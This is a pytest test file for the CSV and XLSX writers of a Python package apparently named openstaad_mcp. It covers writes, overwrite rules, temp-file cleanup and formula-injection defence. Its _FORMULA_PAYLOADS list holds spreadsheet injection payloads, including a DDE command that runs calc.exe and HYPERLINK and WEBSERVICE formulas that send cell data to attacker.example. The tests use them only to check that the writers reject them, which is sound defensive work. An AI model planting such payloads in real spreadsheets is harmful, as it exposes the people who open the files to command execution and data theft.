"""Tests for CSV and XLSX writers: basic writes, overwrite, atomic cleanup, summaries."""

import csv
import os
import time
from pathlib import Path

import openpyxl
import pytest
from openpyxl.worksheet.worksheet import Worksheet

from openstaad_mcp.file_io import CSVWriter, write_output_file
from openstaad_mcp.file_io.path_validator import FileIOError
from openstaad_mcp.file_io.writers import BaseWriter, XLSXWriter

_FORMULA_PAYLOADS = [
    "=cmd|'/c calc.exe'!A0",
    "@SUM(1+9)",
    '=HYPERLINK("http://attacker.example/?d="&A1,"results")',
    '=WEBSERVICE("http://attacker.example/?d="&A1)',
]
_WRITERS = [(CSVWriter, "out.csv"), (XLSXWriter, "out.xlsx")]

# ═══════════════════════════════════════════════════════════════════════════
# CSV Write
# ═══════════════════════════════════════════════════════════════════════════


class TestCSVWrite:
    def test_basic_write(self, tmp_path: Path):
        p = tmp_path / "out.csv"
        data = [["Member", "Fx"], [1, -12.4], [2, -8.1]]
        write_output_file(str(p), data, allowed_dirs=[tmp_path])
        assert p.exists()
        with open(p, encoding="utf-8") as f:
            rows = list(csv.reader(f))
        assert rows[0] == ["Member", "Fx"]

    def test_file_exists_no_overwrite(self, tmp_path: Path):
        p = tmp_path / "exists.csv"
        p.write_text("old", encoding="utf-8")
        with pytest.raises(FileIOError) as exc_info:
            write_output_file(str(p), [["a"], [1]], allowed_dirs=[tmp_path], overwrite=False)
        assert exc_info.value.code == "FILE_EXISTS"

    def test_overwrite_true(self, tmp_path: Path):
        p = tmp_path / "exists.csv"
        p.write_text("old", encoding="utf-8")
        write_output_file(str(p), [["a"], [1]], allowed_dirs=[tmp_path], overwrite=True)
        assert "a" in p.read_text(encoding="utf-8")

    def test_atomic_write_cleanup(self, tmp_path: Path):
        """No temp files left after successful write."""
        p = tmp_path / "out.csv"
        write_output_file(str(p), [["x"], [1]], allowed_dirs=[tmp_path])
        temps = list(tmp_path.glob(".~omcp_*"))
        assert temps == []

    def test_stale_temp_cleanup(self, tmp_path: Path):
        """Old temp files are cleaned up before a new write."""
        stale = tmp_path / ".~omcp_stale.tmp"
        stale.write_text("orphan", encoding="utf-8")
        old_time = time.time() - 7200
        os.utime(stale, (old_time, old_time))

        p = tmp_path / "out.csv"
        write_output_file(str(p), [["x"], [1]], allowed_dirs=[tmp_path])
        assert not stale.exists()

    def test_multi_sheet_to_csv_rejected(self, tmp_path: Path):
        """Multi-sheet dict cannot be written to a CSV file."""
        p = tmp_path / "out.csv"
        data = {"Sheet1": {"columns": ["a"], "rows": [[1]]}}
        with pytest.raises(FileIOError) as exc_info:
            write_output_file(str(p), data, allowed_dirs=[tmp_path])
        assert exc_info.value.code == "SHAPE_EXTENSION_MISMATCH"


# ═══════════════════════════════════════════════════════════════════════════
# XLSX Write
# ═══════════════════════════════════════════════════════════════════════════


class TestXLSXWrite:
    def test_flat_write(self, tmp_path: Path):
        p = tmp_path / "out.xlsx"
        data = [["Member", "Fx"], [1, -12.4]]
        write_output_file(str(p), data, allowed_dirs=[tmp_path])
        wb = openpyxl.load_workbook(p)
        ws = wb.active
        assert isinstance(ws, Worksheet)
        assert ws.cell(1, 1).value == "Member"
        assert ws.cell(2, 2).value == -12.4

    def test_multi_sheet_write(self, tmp_path: Path):
        p = tmp_path / "multi.xlsx"
        data = {
            "Summary": {"columns": ["Member", "Status"], "rows": [[1, "OK"]]},
            "Details": {"columns": ["Member", "Fx"], "rows": [[1, -12.4]]},
        }
        write_output_file(str(p), data, allowed_dirs=[tmp_path])
        wb = openpyxl.load_workbook(p)
        assert "Summary" in wb.sheetnames
        assert "Details" in wb.sheetnames

    def test_overwrite_existing_xlsx(self, tmp_path: Path):
        """Overwriting an existing XLSX file replaces the content entirely."""
        p = tmp_path / "overwrite.xlsx"
        write_output_file(str(p), [["old_col"], ["old_val"]], allowed_dirs=[tmp_path])
        write_output_file(str(p), [["new_col"], ["new_val"]], allowed_dirs=[tmp_path], overwrite=True)
        wb = openpyxl.load_workbook(p)
        ws = wb.active
        assert isinstance(ws, Worksheet)
        assert ws.cell(1, 1).value == "new_col"
        assert ws.cell(2, 1).value == "new_val"

    def test_multi_sheet_overwrite_preserves_new_sheets(self, tmp_path: Path):
        """Overwriting with different sheet names produces only the new sheets."""
        p = tmp_path / "sheets.xlsx"
        old_data = {"OldSheet": {"columns": ["a"], "rows": [[1]]}}
        new_data = {"NewSheet": {"columns": ["b"], "rows": [[2]]}}
        write_output_file(str(p), old_data, allowed_dirs=[tmp_path])
        write_output_file(str(p), new_data, allowed_dirs=[tmp_path], overwrite=True)
        wb = openpyxl.load_workbook(p)
        assert "NewSheet" in wb.sheetnames
        assert "OldSheet" not in wb.sheetnames


# ═══════════════════════════════════════════════════════════════════════════
# Output summary
# ═══════════════════════════════════════════════════════════════════════════


class TestOutputSummary:
    def test_output_summary_csv(self, tmp_path: Path):
        p = tmp_path / "out.csv"
        data = [["Member", "Fx"], [1, -12.4], [2, -8.1]]
        summary = CSVWriter(p).build_summary(data)
        assert summary["rows_written"] == 2
        assert summary["columns"] == ["Member", "Fx"]
        assert len(summary["sample_rows"]) == 2


# ═══════════════════════════════════════════════════════════════════════════
# Formula injection: writers validate on their own
# ═══════════════════════════════════════════════════════════════════════════


def _assert_nothing_written(tmp_path: Path) -> None:
    assert list(tmp_path.iterdir()) == []


class TestWriterFormulaInjection:
    @pytest.mark.parametrize("payload", _FORMULA_PAYLOADS)
    @pytest.mark.parametrize(("writer_cls", "name"), _WRITERS)
    def test_payload_in_body_rejected(self, tmp_path: Path, writer_cls: type[BaseWriter], name: str, payload: str):
        with pytest.raises(FileIOError) as exc_info:
            writer_cls(tmp_path / name).write([["h", "x"], [payload, "ok"]])
        assert exc_info.value.code == "INVALID_RETURN_SHAPE"
        _assert_nothing_written(tmp_path)

    @pytest.mark.parametrize("payload", _FORMULA_PAYLOADS)
    @pytest.mark.parametrize(("writer_cls", "name"), _WRITERS)
    def test_payload_in_header_rejected(self, tmp_path: Path, writer_cls: type[BaseWriter], name: str, payload: str):
        with pytest.raises(FileIOError) as exc_info:
            writer_cls(tmp_path / name).write([[payload], ["ok"]])
        assert exc_info.value.code == "INVALID_RETURN_SHAPE"
        _assert_nothing_written(tmp_path)

    @pytest.mark.parametrize("payload", _FORMULA_PAYLOADS)
    def test_payload_in_multi_sheet_xlsx_rejected(self, tmp_path: Path, payload: str):
        data = {"S1": {"columns": ["h"], "rows": [[payload]]}}
        with pytest.raises(FileIOError) as exc_info:
            XLSXWriter(tmp_path / "out.xlsx").write(data)
        assert exc_info.value.code == "INVALID_RETURN_SHAPE"
        _assert_nothing_written(tmp_path)

    def test_multi_sheet_rejected_by_csv_writer(self, tmp_path: Path):
        with pytest.raises(FileIOError) as exc_info:
            CSVWriter(tmp_path / "out.csv").write({"S1": {"columns": ["h"], "rows": [["ok"]]}})
        assert exc_info.value.code == "SHAPE_EXTENSION_MISMATCH"
        _assert_nothing_written(tmp_path)

    def test_rejected_write_keeps_existing_file(self, tmp_path: Path):
        p = tmp_path / "out.csv"
        p.write_text("old", encoding="utf-8")
        with pytest.raises(FileIOError):
            CSVWriter(p).write([["h"], [_FORMULA_PAYLOADS[0]]], overwrite=True)
        assert p.read_text(encoding="utf-8") == "old"
        assert list(tmp_path.glob(".~omcp_*")) == []

    def test_xlsx_legitimate_strings_are_plain_strings(self, tmp_path: Path):
        p = tmp_path / "out.xlsx"
        XLSXWriter(p).write([["Member", "Status"], [1, "OK"], [2, "a=b"]])
        ws = openpyxl.load_workbook(p).active
        assert isinstance(ws, Worksheet)
        string_cells = [c for row in ws.iter_rows() for c in row if isinstance(c.value, str)]
        assert len(string_cells) == 4
        assert all(c.data_type == "s" for c in string_cells)
